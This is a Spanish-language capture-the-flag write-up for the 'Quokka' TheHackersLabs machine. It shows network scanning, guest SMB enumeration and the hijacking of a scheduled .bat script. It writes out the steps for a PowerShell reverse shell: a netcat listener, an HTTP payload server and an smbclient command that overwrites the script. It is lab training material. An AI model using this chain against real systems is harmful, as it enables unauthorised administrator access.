# Write-up: Quokka - TheHackersLabs

![Logo de Quokka](tu_imagen_de_portada.png)

## 1. Resumen Ejecutivo
| Característica | Detalle |
| :--- | :--- |
| **Objetivo** | Quokka |
| **OS** | Windows Server 2016 Datacenter |
| **Dificultad** | Fácil |
| **Vectores Clave** | SMB Guest Access, Insecure File Permissions, Scheduled Tasks |

---

## 2. Fase de Reconocimiento (Recon)

### Descubrimiento de Host
Se realizó un escaneo ARP en la red local para identificar la IP del objetivo dentro del segmento `192.168.1.0/24`.

<img width="768" height="355" alt="image" src="https://github.com/user-attachments/assets/ea125f2a-522d-49e7-80e6-0d968c4b5148" />

```
sudo nmap -sn 192.168.1.0/24
```

<img width="658" height="704" alt="image" src="https://github.com/user-attachments/assets/3f29a8b2-06ad-41cb-bd51-d3fcf5541ed4" />

> **Nota:** Se identificó la IP `192.168.1.171` gracias al OUI de la MAC asociado a Oracle VirtualBox.

### Escaneo de Puertos

Ejecución de un escaneo SYN agresivo para identificar servicios abiertos:

```
sudo nmap -sS -p- --open --min-rate 5000 -n -Pn 192.168.1.171
```

<img width="676" height="867" alt="image" src="https://github.com/user-attachments/assets/d032d87d-f418-4857-bbba-1a702b89c925" />

* * * * *

3\. Fase de Enumeración
-----------------------

### Identificación de Servicios y Versiones

Se profundizaron los servicios clave descubiertos (`80`, `445`, `5985`):

```
sudo nmap -sCV -p 80,135,139,445,5985 192.168.1.171
```

<img width="945" height="873" alt="image" src="https://github.com/user-attachments/assets/c16507da-1c11-4996-809f-be93a5ac31d7" />

**Hallazgos principales:**

-   **SMB (445):** Permite acceso como `guest`. Firma de mensajes (Signing) desactivada.

-   **HTTP (80):** Servidor IIS 10.0.

### Enumeración de SMB

Uso de `NetExec` para listar recursos compartidos accesibles sin credenciales:

```
nxc smb 192.168.1.171 -u 'guest' -p '' --shares
```

<img width="945" height="873" alt="image" src="https://github.com/user-attachments/assets/6e1f28a5-bd6a-4463-8d20-389feecc3dc5" />

> **Vulnerabilidad detectada:** El recurso compartido `Compartido` permite permisos de **READ, WRITE** para usuarios invitados.

* * * * *

4\. Fase de Explotación (Intrusión)
-----------------------------------

### Análisis del Vector de Ejecución

Al inspeccionar el contenido del recurso compartido, se localizó un script de mantenimiento:

```
smbclient -U 'guest%' //192.168.1.171/Compartido -c 'cd Proyectos/Quokka/Código; get mantenimiento.bat'
```

<img width="753" height="876" alt="image" src="https://github.com/user-attachments/assets/90372c86-f253-4d0a-bcc0-44b9cb2f59fb" />

El script `mantenimiento.bat` contenía una instrucción de descarga y ejecución (IEX) que se activa cada minuto mediante una tarea programada.

<img width="956" height="453" alt="image" src="https://github.com/user-attachments/assets/2562872b-d9fa-436d-88b7-94c65ebf63a6" />

### Ejecución del Secuestro (Hijacking)

Se procedió a crear un **Payload** de PowerShell (`rev.ps1`) y un script de reemplazo (`exploit.bat`).

1.  **Preparación del Listener:** `nc -lvnp 443`

2.  **Servidor de Carga:** `python3 -m http.server 8080`

3.  **Suplantación del Binario:**

<img width="953" height="415" alt="image" src="https://github.com/user-attachments/assets/c63a62ba-f907-4a2c-9185-8395fa94998b" />

```
smbclient -U 'guest%' //192.168.1.171/Compartido -c 'cd Proyectos/Quokka/Código; put exploit.bat mantenimiento.bat'
```

<img width="954" height="275" alt="image" src="https://github.com/user-attachments/assets/2ed22f41-abd4-4df4-a675-5ef9518daeea" />

<img width="697" height="273" alt="image" src="https://github.com/user-attachments/assets/d1152369-a893-46f1-a78f-177bc4555bda" />
<img width="602" height="250" alt="image" src="https://github.com/user-attachments/assets/c05094f6-f962-47a2-a591-0e1d44bbf01a" />
<img width="953" height="364" alt="image" src="https://github.com/user-attachments/assets/312c37ef-46d3-4ab8-bd6c-caebaf59cb01" />

* * * * *

5\. Post-Explotación
--------------------

Al obtener la shell, se confirmó el acceso como administrador del sistema:

```
whoami
# win-vru3gg3dplj\administrador
```

<img width="586" height="154" alt="image" src="https://github.com/user-attachments/assets/d341cd5d-f916-4081-98b5-230435320d19" />


### Flags Obtenidas

-   **User Flag:** `9OWi...`

-   **Root Flag:** `j9eC...`

<img width="563" height="391" alt="image" src="https://github.com/user-attachments/assets/32be94da-c38a-4597-a321-b6d36042d6f1" />
<img width="618" height="91" alt="image" src="https://github.com/user-attachments/assets/c0d3bb91-85d3-4134-b93c-7e8d5c1789ec" />
